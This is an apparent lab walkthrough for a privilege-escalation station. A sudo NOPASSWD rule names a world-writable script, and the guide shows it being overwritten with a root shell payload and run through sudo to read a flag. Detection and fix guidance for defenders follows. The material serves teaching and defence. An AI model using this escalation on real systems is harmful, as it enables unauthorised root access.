# C03 · Station B — NOPASSWD on a world-writable script · ★★☆☆

> **Chapter:** [[Chapter-03-Overview]] · **Previous:** [[C03-Station-A-GTFOBins-sudo-find]] · **Next:** [[C03-Station-C-LD_PRELOAD-env_keep]]
> **Host:** `hollow-dmz-01` · **Foothold:** `labuser1 : password123` · **Goal:** read `/root/flag.txt`
> **Primitive:** overwrite a 0777 script that sudo runs as root, then invoke it.

The sudo rule can be perfect. The sudoers file can be 0440 root-owned. The script's *mode on disk* decides whether root runs its intended code or yours.

---

## 1. Mission brief

Hollow's admins added a nightly backup script and a sudoers rule to let an engineer invoke it. Somewhere along the way the script got `chmod 777`'d "so the ops team can edit it too". The rule never noticed.

---

## 2. Recon

```bash
sudo -l
# (ALL) NOPASSWD: /opt/admin/backup.sh
```

The rule points at a specific script — narrow, specific, "safe"-looking. Check the script:

```bash
ls -la /opt/admin/backup.sh
```

Expected:

```
-rwxrwxrwx 1 root root  139 Nov 13 06:18 /opt/admin/backup.sh
```

Decode the mode left-to-right:

| Position | Characters | Meaning |
|---|---|---|
| 1 | `-` | Regular file. |
| 2-4 | `rwx` | Owner (`root`) can read / write / execute. |
| 5-7 | `rwx` | Group (`root`) can read / write / execute. |
| 8-10 | **`rwx`** | **Everyone else — including `labuser1` — can read / write / execute.** |

Mode `0777` = rwxrwxrwx. The owner is root, but "other" also has `w` — **you can overwrite the file**.

Peek at what root currently runs:

```bash
cat /opt/admin/backup.sh
```

```
#!/bin/bash
# daily log backup -- runs as root via sudo
/usr/bin/tar czf /opt/backups/logs.tgz /var/log 2>/dev/null
echo "backup complete"
```

A legitimate backup script. Legitimate for now.

Check the sudoers file itself just to confirm sudo's *own* perms are correct:

```bash
sudo cat /etc/sudoers.d/rtr-b-script
# labuser1 ALL=(ALL) NOPASSWD: /opt/admin/backup.sh
ls -la /etc/sudoers.d/rtr-b-script
# -r--r----- 1 root root 48 ... /etc/sudoers.d/rtr-b-script    (0440, locked down)
```

The sudoers drop-in is 0440 root — textbook. The bug is not here; the bug is in what the rule *references*.

---

## 3. The flaw (one sentence)

The sudoers entry is locked down, but the script it names is world-writable — so sudo runs whatever bytes happen to be in that file at exec time, and those bytes are now yours.

---

## 4. The exploit

Two commands.

**Overwrite the script:**

```bash
cat > /opt/admin/backup.sh <<'EOF'
#!/bin/bash
/bin/bash -p
EOF
```

Token by token:

| Token | What it does |
|---|---|
| `cat > /opt/admin/backup.sh` | Open the file with `O_WRONLY \| O_CREAT \| O_TRUNC` and write stdin to it. Because mode is 0777, this succeeds without sudo. |
| `<<'EOF'` | Heredoc: everything until a line that is exactly `EOF` becomes stdin. |
| `'EOF'` (quoted) | Suppress shell expansion inside the heredoc. `$`, backticks, `!` all pass through literally. |
| `#!/bin/bash` | Shebang. The kernel reads the first two bytes; on `#!`, it runs the named interpreter on the rest of the file. |
| `/bin/bash -p` | The body. `-p` ("privileged") keeps `euid` and `egid` where sudo set them (both `0`) instead of resetting to `ruid`. Belt-and-braces here (sudo already made all UIDs 0), habit-forming for other stations. |

**Invoke it as root:**

```bash
sudo /opt/admin/backup.sh
```

What lands:

```
root@hollow-dmz-01:/home/labuser1# id
uid=0(root) gid=0(root) groups=0(root)
root@hollow-dmz-01:/home/labuser1# cat /root/flag.txt
R2R{sud0_rules_rules_everything_around_me}
```

### Alternative: one-shot flag read

If you don't need a shell, do the flag read in-line:

```bash
cat > /opt/admin/backup.sh <<'EOF'
#!/bin/bash
cp /root/flag.txt /tmp/flag && chmod 644 /tmp/flag
EOF
sudo /opt/admin/backup.sh
cat /tmp/flag
```

This is the pattern the self-test uses — proves root did the read without opening an interactive shell.

---

## 5. Why it works (the mechanic)

Four facts stack:

1. **Sudo's policy match is on the file *path*.** Sudo checks "is `/opt/admin/backup.sh` an allowed command for labuser1?" It does not (and could not) also check "is the content of this file unchanged since the admin wrote it?".
2. **`execve` reads the file at call time.** When sudo invokes the script, the kernel opens the file and reads it *then*. Whatever bytes are on disk at that moment become the program root runs.
3. **File-mode checks run against the executing UID.** sudo already set `euid=0` before invoking the script. Root can read the script (owner `r`), execute it (owner `x`), and the kernel proceeds.
4. **No TOCTOU race needed.** This is not a race against sudo. You modify the file first, *then* invoke sudo. The file sits on disk with your contents, waiting to be read.

### Timeline

| Time | Who | What |
|-----:|-----|------|
| `T+0` | `labuser1` | `cat > backup.sh … EOF`. File now contains your payload. |
| `T+1` | `labuser1` | `sudo /opt/admin/backup.sh`. |
| `T+1` | sudo | Policy says yes. `setuid(0); execve("/opt/admin/backup.sh", …)`. |
| `T+1` | kernel | Opens the file, reads shebang `#!/bin/bash`, re-execs `/bin/bash backup.sh`. |
| `T+1` | `bash` (root) | Reads the file (owner `r`), executes line by line. Your `/bin/bash -p` lands. |
| `T+1` | root shell | Interactive prompt. Flag read trivially. |

This is the **sudo equivalent** of [[C02-Station-A-Writable-Cron-Script]]. Same root cause (root runs a file you can write), different trigger (`sudo` invocation vs. cron tick).

---

## 6. Pitfalls

### 6a. Missing `+x` kills the whole attack

A script with mode `0666` (rw-rw-rw-) **cannot be executed** — not by root, not by anyone. The kernel enforces `+x` even for root. If you clone this bug into a lab of your own, use `chmod 0777` or `chmod 0766` on the script, not `0666`.

Symptom with `0666`:

```
sudo: /opt/admin/backup.sh: command not found
```

(Sudo reports a misleading "command not found" when the file exists but has no execute bit.)

### 6b. Don't `>` — use `cat >`

`echo payload > script.sh` works for one-liners, but if the first byte isn't `#!`, the kernel will try to execute the file as a native binary and fail. Always start with a shebang via `cat > script <<'EOF'` or `printf '#!/bin/bash\n...' > script`.

### 6c. The sudoers file is red-herring-correct

New operators sometimes waste 20 minutes trying to edit `/etc/sudoers.d/rtr-b-script` (it's 0440 root — locked). The sudoers file is *fine*. The vulnerability is in what the rule points at. Audit the chain, not just the first link.

### 6d. Cleanup if you've "owned" the script

The script is now your payload — subsequent sudo calls will re-trigger it. If you want the lab reset without `make reset-sudo`, restore the original from the Dockerfile text, or just:

```bash
cat > /opt/admin/backup.sh <<'EOF'
#!/bin/bash
/usr/bin/tar czf /opt/backups/logs.tgz /var/log 2>/dev/null
echo "backup complete"
EOF
```

---

## 7. Blue team: detect

Pull every absolute path out of every sudoers rule and check its perms:

```bash
awk '/^[a-zA-Z]/ && /NOPASSWD/ {for (i=1; i<=NF; i++) if ($i ~ /^\//) print $i}' \
    /etc/sudoers /etc/sudoers.d/* 2>/dev/null \
  | sort -u \
  | while read -r p; do
      [ -e "$p" ] && find "$p" -perm /022 -printf '[WRITABLE] %M %u:%g %p\n'
    done
```

Flag by flag:

| Token | What it does |
|---|---|
| `awk '… if ($i ~ /^\//) print $i'` | For every sudoers line with `NOPASSWD`, print each argument starting with `/` (the command path). |
| `sort -u` | Dedupe. |
| `find "$p" -perm /022` | Match if **any** of the group-write / other-write bits is set. (`-perm /mask` is the "OR" of the mask bits.) |

Any `[WRITABLE]` line is a Station B waiting to happen.

Runtime: `auditd` on `-w /opt/admin/backup.sh -p wa -k sudo_script_write` catches the overwrite before sudo is invoked.

---

## 8. Blue team: fix

Immediate:

```bash
chown root:root /opt/admin/backup.sh
chmod 0755 /opt/admin/backup.sh    # or 0700 if the script is only for root
```

| Command | Final state |
|---|---|
| `chown root:root` | Owner and group both root (unchanged, but asserts). |
| `chmod 0755` | Owner `rwx`, group `r-x`, other `r-x`. Readable and executable by anyone, writable only by root. |

Structural fix:

- **CI / monitoring rule:** every script path in any sudoers command spec MUST be root-owned and not group- or other-writable. Add a nightly check (the one-liner in §7 does it).
- **Config management:** every script in a sudoers rule should ship via Ansible / Chef / Puppet / dpkg, not be editable by hand on the server. The config-management tool asserts the final mode on every run.
- **Immutable attribute (defence in depth):** `chattr +i /opt/admin/backup.sh` makes the file unmodifiable even by root until `chattr -i` removes it. Useful for scripts that rarely change.

---

## 9. What you learned

- **A sudo rule is a chain of trust.** The sudoers file, the binary it points at, any scripts that binary invokes, the configs it reads, the `$PATH` it inherits — every link must be as locked down as the first.
- **Script perms matter as much as sudoers perms.** A perfect sudoers file protecting a `chmod 777` script is not security; it's a tripwire for anyone enumerating the box.
- **This is the sudo mirror of a chapter-02 cron bug.** Writable-script-under-privileged-trigger is a class, not a one-off: same root cause as [[C02-Station-A-Writable-Cron-Script]], different trigger (user sudo vs. cron tick). Watch for the *shape* on every engagement, not the specific tool.
- **Audit every path in every sudoers rule.** The §7 one-liner is a 10-second check that would have killed this bug when it was planted.
- **TOCTOU is not needed.** You're not racing anything. The script sits on disk with your bytes; sudo reads it later. This is *why* writable-script sudo bugs are so reliable in the wild.

---

> Next: [[C03-Station-C-LD_PRELOAD-env_keep]] — the sudoers rule is correct, the script is correct, but the **environment** sudo forwards is a code-loading channel.
> Related: [[C02-Station-A-Writable-Cron-Script]] · [[Blue-Team-Playbook]] · [[Glossary]]
